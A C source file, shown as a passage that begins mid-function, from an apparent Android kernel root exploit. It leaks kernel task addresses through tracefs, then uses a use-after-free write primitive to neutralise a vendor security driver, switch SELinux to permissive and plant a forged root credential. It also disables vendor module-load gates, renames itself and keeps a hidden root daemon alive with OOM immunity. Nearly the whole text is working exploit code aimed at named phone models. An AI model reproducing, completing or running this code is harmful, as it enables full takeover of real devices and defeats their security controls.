	struct freq sizes[12];
	struct freq sites[8];
	int nsizes = 0, nsites = 0;
	uint64_t max_alloc = 0, max_site = 0;
	int have_site = 0;

	if (pipe(g_wake) || pipe(g_report))
		return -1;
	if (arm_kmem_cache_alloc() || trace_off_on())
		return -1;
	g_cred_child_pid = fork();
	if (g_cred_child_pid == 0) {
		cred_child();
		/*
		 * cred_child() 的 for(;;) 里没有出口，正常永远不返回。
		 * 万一返回（例如以后有人加 break），绝不能让它接着跑父进程的代码：
		 * 下面第二行就会 close(g_report[1])，父进程从此只能读到 EOF，
		 * 现象恰好是 "[cred] answer EOF (pipe closed, n=0)"。这里留痕并退出。
		 */
		dprintf(STDOUT_FILENO,
			"[child-cred] BUG: cred_child returned pid=%d, exit\n",
			(int)getpid());
		log_sync();
		_exit(0);
	}
	if (g_cred_child_pid < 0)
		return -1;
	close(g_wake[0]);
	close(g_report[1]);
	g_wake[0] = g_report[1] = -1;
	write_file(TRACE "/tracing_on", "0\n");
	/* E3：复用全局 raw 缓冲（不再每次 malloc 4MB） */
	buf = raw_buf(4U << 20);
	if (!buf)
		return -1;
	if (ncpu < 1)
		ncpu = 1;
	for (int cpu = 0; cpu < ncpu; cpu++) {
		char path[128];
		size_t used = 0;
		int fd;
		snprintf(path, sizeof(path), TRACE "/per_cpu/cpu%d/trace_pipe_raw", cpu);
		fd = open(path, O_RDONLY | O_NONBLOCK | O_CLOEXEC);
		if (fd < 0)
			continue;
		for (;;) {
			ssize_t n = read(fd, buf + used, (4U << 20) - used);
			if (n <= 0)
				break;
			used += (size_t)n;
			if (used + 65536 >= (4U << 20))
				break;
		}
		close(fd);
		scanned += used;
		for (size_t i = 8; i + 40 <= used; i++) {
			uint64_t site, ptr, req, alloc;
			uint32_t owner;
			int match, szok;
			size_t sh;
			/* raw record: [trace_entry @i-8][call_site i][ptr i+8]
			 * [bytes_req i+16][bytes_alloc i+24]; trace_entry.pid
			 * (the task doing the alloc) sits at i-4.
			 * 6.13+ 在 ptr 与 bytes_req 之间多了一个 __data_loc name，
			 * 命中时尺寸字段整体后移 8 字节。 */
			memcpy(&site, buf + i, 8);
			memcpy(&ptr, buf + i + 8, 8);
			if ((site >> 48) != 0xffff || (ptr >> 48) != 0xffff || (ptr & 7))
				continue;
			sh = (size_t)rec_has_name_field(buf + i, used - i);
			memcpy(&req, buf + i + 16 + sh, 8);
			memcpy(&alloc, buf + i + 24 + sh, 8);
			if (req < 8 || req > (1U << 22))
				continue;
			/* s->size 必然按 align(0x40) 对齐；object_size 不一定 */
			szok = task_size_in_window(req) ||
			       (task_size_in_window(alloc) && !(alloc & 63));
			memcpy(&owner, buf + i - 4, 4);
			if ((pid_t)owner != getpid()) {
				if (szok)
					foreign++;
				continue;
			}
			freq_add(sizes, 12, &nsizes, alloc);
			freq_add(sites, 8, &nsites, site);
			/* fork 过程中最大的那次 slab 分配就是 task_struct；
			 * 这个值能直接告诉我们本机 arch_task_struct_size 是多少。 */
			if (alloc >= 8 && alloc <= (1U << 20) && alloc > max_alloc) {
				max_alloc = alloc;
				max_site = site;
			}
			if (want_site && site == want_site) {
				match = 1;
				by_site++;
			} else if (szok) {
				match = 2;
				by_size++;
			} else {
				match = 0;
				other++;
			}
			if (!match)
				continue;
			/* call_site 命中是确定性的，优先级高于尺寸窗口；
			 * 一旦拿到 site 命中，就不再让尺寸兜底覆盖它。 */
			if (match == 1) {
				g_task = ptr;
				have_site = 1;
			} else if (!have_site) {
				g_task = ptr;
			}
			hits++;
			dprintf(STDOUT_FILENO,
				"[task] pid=%u by=%s site=%#" PRIx64 " ptr=%#" PRIx64
				" req=%" PRIu64 " alloc=%" PRIu64 "\n",
				owner, match == 1 ? "site" : "size", site, ptr,
				req, alloc);
		}
	}
	/* E3：缓冲由 raw_buf 持有，不在此释放 */
	disarm_kmem_cache_alloc();
	write_file(TRACE "/tracing_on", "0\n");
	dprintf(STDOUT_FILENO,
		"[task] hits=%d by_site=%d by_size=%d foreign=%d other=%d task=%#" PRIx64
		" raw=%zu cpus=%d size=%u..%u want_site=%#" PRIx64
		" max_alloc=%" PRIu64 "@%#" PRIx64 "\n",
		hits, by_site, by_size, foreign, other, g_task, scanned, ncpu,
		TASK_STRUCT_SIZE, TASK_STRUCT_SIZE + TASK_VENDOR_EXTRA_MAX, want_site,
		max_alloc, max_site);
	if (!hits) {
		/* One run must be enough to tell the three failure modes apart:
		 * no records at all -> event never enabled; records but none of
		 * our sizes -> size drift; the fork site present but not matched
		 * -> something even more specific. */
		freq_dump("sizes", sizes, nsizes);
		freq_dump("sites", sites, nsites);
	}
	return hits ? 0 : -1;
}

/*
 * 模块是否已加载：1 = 已加载，0 = 没加载，-1 = 无法判定。
 *
 * /proc/modules 每行首字段就是模块名，这一路最准；/sys/module/<name> 目录
 * 在 built-in 驱动上也存在，所以 sysfs 只在 /proc/modules 打不开时兜底。
 * 失败路径保留原始 errno，便于上层打日志。
 */
static int is_module_loaded(const char *name)
{
	char line[1024], mod[256], path[128];
	struct stat st;
	FILE *fp;
	int hit = 0;

	if (!name || !*name || strlen(name) >= sizeof(mod))
		return -1;
	if (snprintf(path, sizeof(path), "/sys/module/%s", name) >= (int)sizeof(path))
		return -1;

	fp = fopen("/proc/modules", "r");
	if (!fp) {
		int saved = errno;

		if (stat(path, &st) == 0)
			return S_ISDIR(st.st_mode) ? 1 : 0;
		errno = saved;
		return -1;
	}
	while (fgets(line, sizeof(line), fp)) {
		if (sscanf(line, "%255s", mod) == 1 && !strcmp(mod, name)) {
			hit = 1;
			break;
		}
	}
	fclose(fp);

	if (hit)
		return 1;
	if (stat(path, &st) == 0)
		return S_ISDIR(st.st_mode) ? 1 : 0;
	return (errno == ENOENT) ? 0 : -1;
}

/*
 * IQOO 上 vr.ko 把 probe 挂在 __tracepoint_sys_exit 上，任何 euid 变成 0 的
 * 任务在系统调用出口都会被它杀掉，所以 cred 链路必须先知道它在不在。
 * 拿不到状态时按「不在」处理：probe_vr_driver() 只在 1 时动手。
 */
static int has_vr_driver(void)
{
	return is_module_loaded("vr") == 1;
}

/* load_module 门禁由 hooks_defend 提供，拆 kprobe 之前先确认它在 */
static int has_hooks_defend(void)
{
	return is_module_loaded("hooks_defend") == 1;
}

/*
 * stage 0：vr.ko 中和（直接零写，不读）。
 *
 * 不再用 kprobe 读：本机 /sys/kernel/tracing/trace 不可读（日志里
 * "kmalloc verify unavailable errno=13" / "enable=?" 同源），读失败再 return
 * 等于永远中和不掉 vr。而写本身不依赖读——one_uaf(funcs) 只是把链接期地址
 * 编码进伪造的 rb_node，由内核 __rb_change_child 落 8 字节 0；地址由 profile
 * 与符号表保证（__tracepoint_sys_exit + 0x48），写 0 幂等，重打无副作用。
 *
 * 准入只看 has_vr_driver()：/proc/modules 里没有 vr 就不会走到这里。
 * 清没清掉由后续 euid=0 的子进程能否存活来外部验证。
 *
 * 写入窗口必须早于任何 euid=0 的子进程，但并不要求早于 leak_task()：那里 fork
 * 出的 cred 子进程初始仍是 uid 2000，要等 cred 装上去才会变成 0。所以本函数在
 * leak_task() 成功之后、selinux/cred 链路之前调用——此时 g_plant_cred=0，
 * one_uaf(target) 走的就是零写；同时避免了「清 vr 留下 leaked zombie 之后
 * leak_task 失败直接 return 5」那条会把 zombie 交给 init 的 panic 路径。
 */
static void probe_vr_driver(void) {
	uint64_t funcs;
	if (!has_vr_driver()) {
		dprintf(STDOUT_FILENO, "[vr] vr.ko not found\n");
		log_sync();
		return;
	}

	/* 链接地址/偏移由 kernel_offsets.c 或 profile 保证，不在这里校验 */
	funcs = slide_addr(KO_TRACE_SYS_EXIT_LINK) + KO_TRACEPOINT_FUNCS_OFF;
	dprintf(STDOUT_FILENO, "[vr] vr.ko loaded, funcs @ %#" PRIx64 " (tp+%#" PRIx64 "), clearing blind\n",
		funcs, (uint64_t)KO_TRACEPOINT_FUNCS_OFF);
	log_sync();

	g_plant_cred = 0;	/* 显式声明：这次 one_uaf 是零写，不是植 cred */
	/* 不回读：one_uaf 的 ok 只代表「页被回收、armed timer 把孩子打死」。
	 * 地址已知、写 0 幂等，page miss 就再打一次。 */
	int written = 0;
	for (int i = 1; i <= 3 && !written; i++) {
		if (one_uaf(funcs)) {
			dprintf(STDOUT_FILENO, "[vr] attempt %d/3 page miss\n", i);
			continue;
		}
		written = 1;
		dprintf(STDOUT_FILENO, "[vr] attempt %d/3 zero-write done (blind, no re-read)\n", i);
	}
	dprintf(STDOUT_FILENO, "[vr] funcs clear %s\n", written ? "issued" : "FAILED (page miss x3)");
	log_sync();
}

static void read_enforce(void)
{
	char buf[8] = { 0 };
	int fd = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);
	if (fd < 0) {
		dprintf(STDOUT_FILENO, "[SELinux] enforce read errno=%d\n", errno);
		return;
	}
	if (read(fd, buf, sizeof(buf) - 1) > 0)
		dprintf(STDOUT_FILENO, "[SELinux] enforce=%s", buf);
	close(fd);
}

static int enforce_is_permissive(void) {
	char c = 0;
	int fd = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);
	if (fd < 0) return 0;
	if (read(fd, &c, 1) < 0) c = 0;
	close(fd);
	return c == '0';
}

/*
 * R1：从 uaf_plant_main 抽出的参数解析。
 *
 * 返回 daemon_exit（1 = 注入成功后主进程退出，页面交由 cred 子进程驻留）。
 * 未识别的参数静默忽略；常用组合是 --slide / --daemon-exit。
 * page_offset 不接受外部输入，一律由 calibrate_page_offset() 现场测量。
 */
static int parse_args(int argc, char **argv)
{
	int daemon_exit = 0;
	for (int i = 1; i < argc; i++) {
		if (!strcmp(argv[i], "--slide") && i + 1 < argc) {
			g_slide = strtoull(argv[++i], NULL, 0);
			g_slide_given = 1;
		}
		else if (!strcmp(argv[i], "--daemon-exit"))
			daemon_exit = 1;
	}
	return daemon_exit;
}

int uaf_plant_main(int argc, char **argv)
{
	struct sigaction action = { .sa_handler = on_alarm };

	/*
	 * g_wake/g_report 的读端可能先死：cred child 一退出，父进程再往管道里
	 * 写就是 SIGPIPE，默认动作直接杀进程。
	 * 实测（一加/iqoo 6.12，kitimer_node=0x78）："[cred] install not verified
	 * (arc=-1)" 之后走 spawn_page_holder() -> request_oom_immune()，那一写
	 * 直接把主进程带走，日志停在 "[hold] page holder #1"，ruby 侧拿到
	 * rc=141，后面 11 次 attempt 一次都没跑到。忽略之后 write 只返回 EPIPE，
	 * 失败路径才能继续重试。
	 */
	signal(SIGPIPE, SIG_IGN);

	/* 一启动就改名：覆盖本体进程，以及 exec_fn 里 execve("/proc/self/exe")
	 * 之后重新进入本函数的那份镜像。子进程 fork/clone 时自动继承。 */
	rename_self_comm();

	// initialize offset table (from kernel_table)
	if (init_offsets() != 0) {
		fprintf(stderr, "[config] error: failed to init kernel offset table\n");
		return 1;
	}
	
	if (argc > 1 && !strcmp(argv[1], "--exec-ok"))
		_exit(0);
	/* cred/node 的摆放方式已由 init_offsets 按 profile 定好，DELTA 必须与之匹配 */
	if (cred_split_layout_ok())
		return 1;
	/* --daemon-exit: after the plant succeeds, hand the pages over to a detached
	 * daemon child and let this process return, so the caller is not
	 * blocked on a process that has to live forever.
	 * R1：解析逻辑已抽出为 parse_args。 */
	int daemon_exit = parse_args(argc, argv);
	if (!g_slide_given) {
		fprintf(stderr, "[error] --slide missing: pass the value printed by "
			"calibrate-a (e.g. --slide 0x1f200000)\n");
		return 1;
	}
	dprintf(STDOUT_FILENO, "[mode] daemon_exit=%d\n", daemon_exit);
	dprintf(STDOUT_FILENO, "[slide] %#" PRIx64 "\n", g_slide);
	prepare_tmp_dir();
	/*
	 * page_offset 只能现场测量：不接受命令行/JSON 输入，也没有默认值。
	 * 标定只用 k_itimer 的大小和 order-1 pfn，不依赖 slide；测不出来就
	 * 退出，避免拿错误基址继续解 pfn。
	 */
	g_page_offset = calibrate_page_offset();
	if (!g_page_offset) {
		fprintf(stderr, "[calib] error: page_offset measurement failed "
			"(kprobe profile / PAGE_SIZE mismatch / tracefs unavailable?)\n");
		return 1;
	}
	log_sync();
	print_cfg();
	/*
	 * 几何门禁：4K/8K 走 legacy，其它页大小走 bucket（见 spray_geom()）。
	 * 太小的 victim 块（< 8KB）装不下 node，直接退出，免得白喷一轮还留
	 * leaked zombie。
	 */
	if (geom_supported())
		return 1;
	if (argc > 1 && argv[1][0] != '-')
		g_shift = (unsigned)atoi(argv[1]);
	sigaction(SIGALRM, &action, NULL);
	ipc = mmap(NULL, KO_PAGE_SIZE, PROT_READ | PROT_WRITE,
		   MAP_SHARED | MAP_ANONYMOUS, -1, 0);
	if (ipc == MAP_FAILED)
		return 1;
	memset(ipc, 0, sizeof(*ipc));
	/*
	 * 父进程只负责 trace/喷涂，不需要和 child 的 CPU0 绑在一起；放到最后
	 * 一个 CPU（通常是大核）能更快从 poll 唤醒并发出第一次 8KB 分配。
	 */
	int pcpu = cpu_count() - 1;
	if (pcpu < 0)
		pcpu = 0;
	if (pin_cpu(pcpu) && pin_cpu(0))
		return 1;
	g_ctx = calloc(MAX_RINGS, sizeof(*g_ctx));
	if (!g_ctx)
		return 1;
	dprintf(STDOUT_FILENO, "[id] uid=%u euid=%u gid=%u\n", getuid(), geteuid(), getgid());
	read_enforce();
	g_nrings = 0;
	if (write_file(TRACE "/buffer_size_kb", "16384\n"))
		dprintf(STDOUT_FILENO, "[warn] buffer_size_kb not writable, continuing\n");
	if (leak_task()) {
		dprintf(STDOUT_FILENO, "[task] leak failed\n");
		disarm();
		return 5;
	}
	g_plant_cred = 0;
	/* vr.ko：读 funcs → 为 0 跳过 → 非 0 清 0 → 回读确认（早于任何 euid=0 的子进程） */
	probe_vr_driver();
	{
		uint64_t sel = slide_addr(SELINUX_LINK) - 7;
		int sel_off = 0;
		if (enforce_is_permissive()) {
			dprintf(STDOUT_FILENO, "[selinux] already permissive\n");
			sel_off = 1;
		} else {
			for (int i = 1; i <= 12 && !sel_off; i++) {
				dprintf(STDOUT_FILENO,
					"[selinux] attempt %d/12 target=%#" PRIx64 "\n",
					i, sel);
				/* one_uaf 的 ok 只是“页被回收”，必须回读 enforce 才算数 */
				if (!one_uaf(sel) && enforce_is_permissive())
					sel_off = 1;
				else
					dprintf(STDOUT_FILENO,
						"[selinux] attempt %d did not take effect\n", i);
			}
		}
		if (sel_off) {
			dprintf(STDOUT_FILENO, "[GHOSTKEY] SELINUX IS NOW PERMISSIVE (enforcing=0)\n");
			log_sync();
			{
				int bypass_rc = check_oplus_device_bypass();
				dprintf(STDOUT_FILENO, "[oplus] bypass rc=%d\n", bypass_rc);
			}
			log_sync();
		} else {
			dprintf(STDOUT_FILENO, "[selinux] write failed after 12 attempts, keep enforcing\n");
		}
	}
	g_plant_cred = 1;
	int rooted = 0;
	for (int attempt = 1; attempt <= 12 && !rooted; attempt++) {
		unsigned uid = 1, euid = 1;
		int fixed_uid = -1, fixed_suid = -1;
		dprintf(STDOUT_FILENO, "[cred] plant attempt %d/12\n", attempt);
		g_plant_cred = 1;
		if (one_uaf(0))
			continue;
		g_plant_cred = 0;
		dprintf(STDOUT_FILENO, "[cred] installed at %#" PRIx64 "\n", g_cred_kva);
		log_sync();
		/* /proc/<pid>/status 读 real_cred（task+0x818），exploit 只改 cred
		 * （task+0x820），这里必然还是 2000 / CapEff 0，仅作对照，不是失败判据。 */
		log_proc_uid(g_cred_child_pid);
		/*
		 * one_uaf 的 ok 只证明“这个 PFN 被谁分配过”，不证明 rb_erase 真的
		 * 写到了 task->cred。install 真落地时：
		 *   - euid/egid 来自 pattern 的 +0x18，已经是 0；
		 *   - uid/gid (+0x08) 还是 &task->cred 的低/高 32 位，等下一轮才清。
		 * 所以先问 child：euid==0 才继续做零写；否则后面的 one_uaf(cred+8)
		 * 就是在往一个没有被安装的地址写 0，只会把内核踩坏。
		 */
		{
			unsigned iuid = 1, ieuid = 1;
			int arc = ask_child(&iuid, &ieuid);
			if (arc || ieuid != 0) {
				dprintf(STDOUT_FILENO,
					"[cred] install not verified (uid=%u euid=%u arc=%d), skip fixes\n",
					iuid, ieuid, arc);
				/*
				 * arc==0 且 euid!=0：确认 task->cred 没被改，这次 reclaim
				 * 的页可以释放；arc!=0 时 child 没答，无法判断是否已安装，
				 * 不能释放，保留，并让父进程驻留下来钉住它。
				 */
				if (arc == 0) {
					destroy_rings();
				} else {
					/* child 没答 = 无法判断这一轮的页是不是 cred 页，
					 * 只能当它已经在用：钉住 + 上 OOM 免疫。 */
					g_hold_for_cred = 1;
					spawn_page_holder();
					request_oom_immune();
				}
				if (kill(g_cred_child_pid, 0) != 0) {
					dprintf(STDOUT_FILENO,
						"[cred] cred child %d is gone, abort\n",
						g_cred_child_pid);
					break;
				}
				continue;
			}
			/* install 已落地：fake cred 页必须一直钉住 */
			g_hold_for_cred = 1;
			/* 从这一刻起页就是"活的"，立刻上一份 fd 副本 + OOM 免疫，
			 * 别等到整个 cred 阶段跑完才做保护。 */
			spawn_page_holder();
			request_oom_immune();
			dprintf(STDOUT_FILENO,
				"[cred] install verified (euid=0 uid=%u dirty)\n", iuid);
		}
		/*
		 * +0x08 的语义随 cred_uid 宽度变化，判据必须跟着变：
		 *
		 *   cred_uid=4（5.15/6.1）：cred+4 = uid，cred+8 = gid/suid。
		 *     uid 在 pattern 里（cred[0]=2 那次 8 字节写）就已经是 0，所以拿
		 *     getuid() 当“写完了”的判据会在第一轮直接 break，cred+8 的零写
		 *     一次都不会执行 —— 而 rb_erase 的 __rb_change_child 已经把
		 *     &task->cred 写进了 cred+8，结果就是 gid = 内核指针低 32 位、
		 *     suid = 高 32 位。因此这里先无条件写一次（此时 euid==0 已确认，
		 *     cred+8 就是我们自己的 cred），再用 getgid() 复核：一次 8 字节写
		 *     同时清掉 gid 和 suid，gid==0 就是“这一写落地了”的证据。
		 *
		 *   cred_uid=8（6.6+）：cred+8 = uid/gid，同样被
		 *     __rb_change_child 弄脏，uid 一定非 0，getuid() 能如实反映写没
		 *     写进去，直接用它判定。
		 *
		 * +0x10 在 cred_uid=8 时是 suid/sgid，不影响 getuid()/geteuid()，
		 * 下面那个循环会跳过；5.15/6.1 的 +0x10 是 sgid/euid，euid 由 memset
		 * 保持 0，保留该循环只作兜底。
		 *
		 * one_uaf 返回 0 仍然只是“页被分配过”，不保证 0 真的写到了 cred+8，
		 * 所以每一次写之后都要用 child 的 gid/uid 复核，没落地就重试。
		 */
		/*
		 * install 已确认落地（euid==0），fake cred 页被 socket 钉住，
		 * task->cred 就指着它 —— one_uaf(cred+8) 再怎么写也只会写进
		 * 我们自己的 cred，不会踩坏别的东西，所以这里可以放心重试。
		 *
		 * 每次重试的成败取决于“这一轮 8K 页回收竞态有没有赢”，实测单次
		 * 命中率 p 只有 0.17~0.6。budget=3 时错过一轮就退回重新 plant
		 * （重新 plant 本身又只有 17% 成功率）；budget=10 时
		 *   1-(1-0.17)^10 ≈ 84%，1-(1-0.6)^10 ≈ 99.99%
		 * 远好于“3 次全 miss 就丢掉一次已验证的 install”。
		 */
		int wbudget = (CRED_UID_OFF < 8) ? 4 : 10;
		/*
		 * split 布局下 cred+8 是 pattern 的"parent 台账"node_kva，
		 * rb_erase 又会把它改成 &task->cred，也就是 uid/gid 里塞满内核指针。
		 * 必须显式零写，不能只在 uid_off<8 时才补。
		 */
		(void)one_uaf(g_cred_kva + 8);
		for (int i = 0; i < wbudget && fixed_uid; i++) {
			unsigned tu = 1, te = 1, tg = 1, tge = 1;
			int ok = ask_child_full(&tu, &te, &tg, &tge) == 0 &&
				 (CRED_UID_OFF < 8 ? tg == 0 : tu == 0);
			dprintf(STDOUT_FILENO,
				"[cred] cred+8 fix i=%d uid=%u gid=%u %s\n",
				i, tu, tg, ok ? "ok" : "retry");
			fixed_uid = ok ? 0 : -1;
			if (!ok)
				(void)one_uaf(g_cred_kva + 8);
		}
		if (CRED_UID_OFF < 8) {
			for (int i = 0; i < 3 && fixed_suid; i++) {
				unsigned tu = 1, te = 1;
				if (ask_child(&tu, &te) == 0 && te == 0)
					break;
				(void)one_uaf(g_cred_kva + 16);
			}
			{
				unsigned tu = 1, te = 1;
				fixed_suid = (ask_child(&tu, &te) == 0 && te == 0) ? 0 : -1;
			}
		} else {
			fixed_suid = 0;
		}
		if (ask_child(&uid, &euid) == 0 && uid == 0 && euid == 0) {
			rooted = 1;
			g_hold_for_cred = 1;
			spawn_page_holder();
			request_oom_immune();
		}
		else if (uid == 1 && euid == 1)
			dprintf(STDOUT_FILENO, "[cred] child did not answer\n");
		else
			dprintf(STDOUT_FILENO, "[cred] still uid=%u euid=%u\n", uid, euid);
	}
	if (!rooted) {
		/* cred 子进程都没了就没有“持有页”的意义了，直接让调用方拿到失败码 */
		if (kill(g_cred_child_pid, 0) != 0) {
			dprintf(STDOUT_FILENO, "[uaf] cred child is gone, giving up\n");
			disarm();
			hold_leaked_zombies("cred-gone");
			return 5;
		}
		/*
		 * 子进程还在但没拿到 root。父进程退出是否安全，取决于有没有东西
		 * 依赖本进程钉住的页：
		 *   - g_hold_for_cred：某次 install 已确认落地（euid==0），或者 child
		 *     没答、无法判断 —— child 的 task->cred 可能就指着这些页，退出即悬空；
		 *   - g_leaked_zombies：本进程一退，zombie 会 reparent 给 init，
		 *     回收时可能踩到已释放的页。
		 * 两者都不成立才能真正退出，让外层脚本打到 DONE_MARKER。
		 */
		if (!g_hold_for_cred && g_leaked_zombies <= 0) {
			unsigned char bye = 0xBB;
			dprintf(STDOUT_FILENO, "[uaf] missed page, nothing pinned, giving up\n");
			disarm();
			/* 让 child 自己 retire，否则它会带着真 cred 变成孤儿进程 */
			(void)write(g_wake[1], &bye, 1);
			return 5;
		}
		signal(SIGHUP, SIG_IGN);
		signal(SIGTERM, SIG_IGN);
		signal(SIGPIPE, SIG_IGN);
		dprintf(STDOUT_FILENO, "[uaf] missed page; holding zombie\n");
		dprintf(STDOUT_FILENO, "%s\n", SKROOT_DONE_MARKER);
		/* 失败/半成功收尾也要留一份 fd 副本，主进程被 kill 时页不至于丢 */
		spawn_page_holder();
		/* 子进程还是 root 就替我们把常驻进程的 oom_score_adj 压到 -1000；
		 * 它要是没 root，写失败只会多一行日志。 */
		request_oom_immune();
		log_sync();
		for (;;)
			pause();
	}
	spawn_page_holder();
	/* 最后一次保管者已经 fork 完，让它把这一代也纳入 OOM 免疫 */
	request_oom_immune();
	/* root 已落地、脚本还没放：先把 load_module 上的厂商 kprobe 和
	 * module_notify_list 上的厂商 notifier 拆掉，否则脚本里的 insmod 会在
	 * 门禁处被拦。失败只记日志，不阻塞脚本。 */
	kill_load_module_gate();
	dprintf(STDOUT_FILENO, "[cred] child=%d holding pages (parent pid=%d)\n",
		g_cred_child_pid, getpid());
	dprintf(STDOUT_FILENO, "skroot_cve98260_pid=%d\n", g_cred_child_pid);
	log_sync();
	/*
	 * Two exit models.
	 *
	 * --daemon-exit (the one to use): tell the cred child the exploit is done.
	 * It releases the script runner (which execs g_root_script_path as uid 0), then
	 * parks holding the forged-cred pages with stdio on /dev/null. This process
	 * then retires -- unless the pages still need it (hold_leaked_zombies).
	 *
	 * Without the flag: stay resident and wait for the child (reference
	 * implementation behaviour), which means the script is never released.
	 */
	if (daemon_exit) {
		unsigned char daemon_cmd = 0xAA;
		ssize_t sent;
		/* write 到管道也可能被信号打断，重试一次别把收尾卡在这里 */
		do {
			sent = write(g_wake[1], &daemon_cmd, 1);
		} while (sent < 0 && errno == EINTR);
		if (sent == 1) {
			dprintf(STDOUT_FILENO, "[cred] sent daemon command to child\n");
			log_sync();
			char ack[32];
			ssize_t got = read(g_report[0], ack, sizeof(ack) - 1);
			if (got > 0) {
				ack[got] = 0;
				dprintf(STDOUT_FILENO, "[cred] child ack: %s", ack);
			}
			close(g_wake[1]);
			close(g_report[0]);
			dprintf(STDOUT_FILENO,
				"[cred] main process exiting, child becomes daemon\n");
			/* 有 leaked zombie 时不能退出，否则 zombie reparent 给 init 会崩 */
			hold_leaked_zombies("daemon-exit");
			return 0;
		}
		dprintf(STDOUT_FILENO, "[cred] failed to send daemon command\n");
	}
	int ticks = 0;
	for (;;) {
		int status = 0;
		pid_t done = waitpid(g_cred_child_pid, &status, WNOHANG);
		if (done == g_cred_child_pid) {
			dprintf(STDOUT_FILENO,
				"[cred] child exited (status=%d), releasing pages\n",
				status);
			break;
		}
		if (done < 0 && errno != EINTR) {
			dprintf(STDOUT_FILENO, "[cred] waitpid failed errno=%d\n", errno);
			break;
		}
		/* Heartbeat: proves on the next device run whether this loop is alive
		 * and whether the child holding the pages is still running. */
		if (++ticks % 5 == 0) {
			char alive = (kill(g_cred_child_pid, 0) == 0) ? '1' : '0';
			/* ticks are 200ms each, so one second is ticks/5. The old
			 * "ticks * 5" label overstated elapsed time by 25x and made the
			 * device log read "25 s" after roughly one real second. */
			dprintf(STDOUT_FILENO,
				"[cred] waiting for child %d (alive=%c) %ds\n",
				g_cred_child_pid, alive, ticks / 5);
		}
		struct timespec nap = { .tv_sec = 0, .tv_nsec = 200000000L };
		nanosleep(&nap, NULL);
	}
	free_aio_hold();
	close_stream();
	dprintf(STDOUT_FILENO, "[uaf] exploit finished, exiting cleanly\n");
	hold_leaked_zombies("finished");
	return 0;
}
